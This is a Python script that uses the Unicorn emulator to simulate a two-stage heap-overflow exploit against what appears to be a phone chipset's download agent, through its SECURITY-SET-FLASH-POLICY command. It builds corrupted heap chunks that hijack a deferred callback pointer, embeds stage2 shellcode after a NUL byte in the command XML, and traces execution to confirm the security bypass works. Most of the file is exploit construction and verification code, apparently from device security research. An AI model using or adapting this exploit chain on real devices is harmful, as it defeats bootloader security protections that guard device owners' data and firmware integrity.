#!/usr/bin/env python3
"""Full main-loop simulation of the SECURITY-SET-FLASH-POLICY overflow in post-boot heap.

Modes:
  stub     - minimal 2-instruction payload (DPC hijack sanity check)
  stage    - two-stage bypass: stage1 in overflow chunk (da2_bypass_stage1.bin),
             stage2 embedded after NUL in command XML buffer (da2_bypass_stage2.bin)
  <file>   - single-stage payload file, old DPC-at-0x400650e8 scheme
"""
import os
import struct
import sys
from unicorn import *
from unicorn.arm_const import *

HERE = os.path.dirname(os.path.abspath(__file__))
if HERE not in sys.path:
    sys.path.insert(0, HERE)
import kl8_da2_exploit_sim as M

STUB_SC = M.p32(0xE3A00042) + M.p32(0xE12FFF1E)  # mov r0,#0x42 ; bx lr
STAGE2_OFF = 0x400
XML_PAD_LEN = 179  # keep XML non-NUL bytes within first 179 (later overwritten by ERR xml)
INSTALL_A = 0x40002420
GET_HW_INFO = 0x400070f8


def setup_boot(uc, sim):
    CFG = 0x60000000
    uc.mem_map(CFG, 0x1000)
    cfg = bytearray(0x48)
    struct.pack_into("<I", cfg, 0, 0xfe4a4d42)
    uc.mem_write(CFG, bytes(cfg))
    sim.w32(M.G_FLAGS, 0)
    sim.w32(M.G_LOG_LEVEL, 0x20)
    sim.w32(M.G_PACKET_LEN, 0x100000)
    sim.w32(M.DPC, 0)
    sim.w32(M.DPC_CB, 0)
    sim.w32(M.DPC_ARG, 0)
    sim.w32(M.SLA_OK, 0)
    sim.w32(0x40060394, 0)
    uc.mem_write(0x4000b3b0, M.p32(0xE3A00000) + M.p32(0xE12FFF1E))
    for a in (0xb8,0xbc,0xc0,0xc4,0xd0,0xd4,0xd8,0xdc,0xe8,0xec,0xf0,0xf4,0x100,0x104,0x108,0x10c,
              0x120,0x124,0x128,0x12c,0x138,0x13c,0x140,0x144,0x150,0x154,0x158,0x15c,0x168,0x16c,0x170,0x174):
        uc.mem_write(0x40000000 + a, M.p32(0xE1A00000))
    # simulation stubs for hardware-only paths
    uc.mem_write(0x40020b40, M.p32(0xE3A00077) + M.p32(0xE12FFF1E))
    uc.mem_write(0x40022f00, M.p32(0xE12FFF1E))
    uc.mem_write(0x40022fc0, M.p32(0xE12FFF1E))
    uc.mem_write(0x4003f550, M.p32(0xE3A00000) + M.p32(0xE12FFF1E))

    def _unmapped(uc, access, address, size, value, user):
        page = address & ~0xFFF
        try:
            uc.mem_map(page, 0x1000)
            return True
        except UcError as ex:
            print("automap fail", hex(address), ex)
            return False
    uc.hook_add(UC_HOOK_MEM_READ_UNMAPPED | UC_HOOK_MEM_WRITE_UNMAPPED | UC_HOOK_MEM_FETCH_UNMAPPED, _unmapped)
    return CFG


def build_stage_chunk(sc1, next_chunk=M.SENTINEL):
    """Chunk layout for merge-write DPC hijack:
      w0 = b +0x10 (from B+0xc to B+0x1c)
      w1 = R.prev = DPC_CB-4 0x400650e8 (backward merge / insert-free anchor)
      w2 = R.next = SENTINEL 0x400651c8     (keeps insert-free traversal clean)
      w3 = R.len  = 0xE19FFFF0            (merged B.len = 0xE1A00000 NOP)
      w4.. = stage1
    """
    branch = 0xEA000002
    hdr = M.p32(branch) + M.p32(0x400650E8) + M.p32(next_chunk) + M.p32(0xE19FFFF0)
    return hdr + sc1


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "stub"
    sim = M.Sim()
    uc = sim.uc
    CFG = setup_boot(uc, sim)
    sim.cur_phase = "boot"
    sim.events = []
    sim.reads = []
    uc.reg_write(UC_ARM_REG_R0, CFG)
    print("start boot", flush=True)
    try:
        uc.emu_start(0x40000000, 0, timeout=0, count=50_000_000)
    except UcError as e:
        print("[!] boot UcError", e, sim._regs_line())
    print("boot stopped pc", hex(uc.reg_read(UC_ARM_REG_PC)), "events", len(sim.events), flush=True)

    sc2 = None
    if mode == "stub":
        sc1 = STUB_SC
        chunk = M.build_chunk_xml(sc1)
        xml_payload = M.build_policy_xml() + b"\x00"
        old_scheme = True
    elif mode == "stage":
        sc1 = open(os.path.join(M.HERE, "da2_bypass_stage1.bin"), "rb").read()
        sc2 = open(os.path.join(M.HERE, "da2_bypass_stage2.bin"), "rb").read()
        assert len(sc1) <= 0x30
        chunk = build_stage_chunk(sc1)
        raw = M.build_policy_xml()
        assert len(raw) <= XML_PAD_LEN, len(raw)
        xml_payload = (raw + b" " * (XML_PAD_LEN - len(raw)) + b"\x00"
                       + b" " * (STAGE2_OFF - XML_PAD_LEN - 1) + sc2)
        assert len(xml_payload) == STAGE2_OFF + len(sc2), len(xml_payload)
        old_scheme = False
    else:
        sc1 = open(os.path.join(M.HERE, mode), "rb").read()
        chunk = M.build_chunk_xml(sc1)
        xml_payload = M.build_policy_xml() + b"\x00"
        old_scheme = True

    hw_xml = ('<?xml version="1.0" encoding="utf-8"?><da><version>1.0</version>'
              '<command>CMD:GET-HW-INFO</command><arg></arg></da>').encode() + b"\x00"
    sim.reads = [
        b"OK\x00",            # ack to CMD:START
        xml_payload,          # exploit command XML (+ stage2 after NUL)
        b"OK\x00",            # ack to handler CMD:DOWNLOAD-FILE
        b"OK@0xffffffff\x00", # advertised size
        b"OK@0x0\x00",        # chunk meta
        chunk,                # overflow chunk
        b"NO\x00",            # abort -> ERR path
        b"OK\x00",            # final ACK to CMD:END
        # --- after DPC returns, main loop continues ---
        b"OK\x00",            # ack to second CMD:START
        hw_xml,               # next command: block A GET-HW-INFO
        b"OK\x00",            # ack to handler download (if any)
        b"OK\x00",            # final ACK
        b"OK\x00",
        b"OK\x00",
    ]
    sim.writes = []
    sim.events = []

    def hook(addr, name, stop=False):
        def cb(uc, a, sz, user):
            if name == "mainloop":
                old = sim.r32(0x4006aab0)
                if old != 0:
                    print("forcing [0x4006aab0] %08x -> 0" % old)
                    sim.w32(0x4006aab0, 0)
            if name == "blx_dpc":
                print("AT BLX_DPC:", sim._regs_line())
                print("  THEHEAP=%08x %08x S=%08x %08x" % (
                    sim.r32(M.THEHEAP), sim.r32(M.THEHEAP + 4),
                    sim.r32(M.SENTINEL), sim.r32(M.SENTINEL + 4)))
                print("  list:", sim.list_dump())
                r4 = uc.reg_read(UC_ARM_REG_R4)
                try:
                    print("  mem@r4:", sim.mem(r4, 0x40).hex())
                except Exception as ex:
                    print("  mem@r4 fail", ex)
                try:
                    print("  cmdbuf:", sim.mem(uc.reg_read(UC_ARM_REG_R10), 0x110))
                except Exception as ex:
                    print("  cmdbuf dump fail", ex)
            sim.events.append(("HIT", sim.cur_phase, name,
                               f"sp={uc.reg_read(UC_ARM_REG_SP):08x} lr={uc.reg_read(UC_ARM_REG_LR):08x}"))
            print("HIT", name, flush=True)
            if name in ("after_dpc", "blx_dpc"):
                print("  REGS", name, sim._regs_line(), flush=True)
            if stop:
                sim.stop_hit = ("hit", name)
                uc.emu_stop()
        uc.hook_add(UC_HOOK_CODE, cb, begin=addr, end=addr)

    for addr, name in ((0x40001508, "main_thread"), (0x4000267c, "blockB"), (0x4000a958, "mainloop"),
                       (0x4000ab3c, "xml_parse_mainloop"), (0x4000ad3c, "call_handler"),
                       (0x4000ae5c, "dpc_check"), (0x4000ae94, "blx_dpc"), (0x4000ae98, "after_dpc")):
        hook(addr, name)
    if mode == "stage":
        hook(INSTALL_A, "install_blockA")
        hook(GET_HW_INFO, "GET_HW_INFO_handler", stop=True)
        for addr, nm in ((0x4000a9d8, "loop_top"), (0x4000aa14, "pre_read"), (0x4000aecc, "tail"),
                         (0x4027ab40, "stage2_enter"), (0x4027ab58, "stage2_exit")):
            def mk(nm2):
                def cb(uc, a, sz, user):
                    print("DBG", nm2, sim._regs_line(), flush=True)
                return cb
            uc.hook_add(UC_HOOK_CODE, mk(nm), begin=addr, end=addr)
        def _trace_stage1(uc, a, sz, user):
            if 0x402fa750 <= a < 0x402fa7a0:
                print("ST1", hex(a), "r0=%08x r1=%08x r2=%08x r3=%08x r5=%08x sp=%08x" % (
                    uc.reg_read(UC_ARM_REG_R0), uc.reg_read(UC_ARM_REG_R1),
                    uc.reg_read(UC_ARM_REG_R2), uc.reg_read(UC_ARM_REG_R3),
                    uc.reg_read(UC_ARM_REG_R5), uc.reg_read(UC_ARM_REG_SP)), flush=True)
        uc.hook_add(UC_HOOK_CODE, _trace_stage1)

    sim.cur_phase = "main"
    sim.stop_hit = None
    uc.reg_write(UC_ARM_REG_SP, M.STACK_TOP)
    uc.reg_write(UC_ARM_REG_LR, M.STOP1)
    uc.reg_write(UC_ARM_REG_R0, 0)
    uc.reg_write(UC_ARM_REG_R1, 0)
    uc.reg_write(UC_ARM_REG_R2, CFG)
    uc.reg_write(UC_ARM_REG_R3, 0)
    print("start main thread", flush=True)
    try:
        uc.emu_start(0x40001508, M.STOP1, timeout=0, count=200_000_000)
    except UcError as e:
        print("[!] main UcError", e, sim._regs_line())
        pc = uc.reg_read(UC_ARM_REG_PC)
        for a in (pc - 8, pc - 4, pc):
            try:
                print(f"  @{a:08x}: {M.u32(sim.mem(a, 4)):08x}")
            except Exception:
                pass
    print("main stopped pc", hex(uc.reg_read(UC_ARM_REG_PC)), "stop_hit", sim.stop_hit, "events", len(sim.events), flush=True)
    print(sim._regs_line())
    print("DPC cb=%08x arg=%08x key=%08x SLA_OK=%08x reghead=%08x" % (
        sim.r32(M.DPC_CB), sim.r32(M.DPC_ARG), sim.r32(M.DPC), sim.r32(M.SLA_OK), sim.r32(0x40060394)))
    if mode == "stage":
        print("regA/list A:")
        p = sim.r32(0x40060394)
        cnt = 0
        seen = set()
        while p and p not in seen and cnt < 40:
            seen.add(p)
            try:
                nxt = sim.r32(p)
                cat = sim.r32(p + 4)
                nm = sim.r32(p + 8)
                h = sim.r32(p + 0x10)
                s = sim.mem(nm, 60).split(b"\x00")[0] if nm else b""
                cat_s = sim.mem(cat, 8).split(b"\x00")[0] if cat else b""
                print(f"   entry {p:08x} next={nxt:08x} cat={cat_s} name={s} handler={h:08x}")
                p = nxt
                cnt += 1
            except UcError as e:
                print("   entry read fail", hex(p), e)
                break
    for ev in sim.events:
        if ev[0] in ("HIT", "write", "read", "calloc-ret", "malloc-ret", "free") or (ev[0] in ("malloc", "calloc") and ev[1] != "boot"):
            print("   ", ev)
    print("=== full writes ===")
    for i, w in enumerate(sim.writes):
        print(i, len(w), repr(w[:300]))
    print("=== final heap ===")
    sim.dump_heap_state("after full flow")
    print("  list:", sim.list_dump())


if __name__ == "__main__":
    main()
